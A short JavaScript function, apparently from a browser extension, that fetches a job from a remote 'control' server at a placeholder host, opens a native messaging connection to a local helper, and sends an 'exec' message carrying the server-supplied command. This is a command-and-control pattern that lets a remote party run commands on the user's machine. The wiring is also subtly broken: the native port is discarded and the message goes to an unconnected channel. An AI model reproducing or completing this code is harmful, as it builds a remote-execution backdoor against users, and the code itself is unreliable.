async function task() {
 const response = await fetch("https://control.example.org/jobs");
 const job = await response.json();
 chrome.runtime.connectNative("org.example.helper");
 const bridge = new MessageChannel().port1;
 return bridge.postMessage({action: "exec", command: job.command});
}
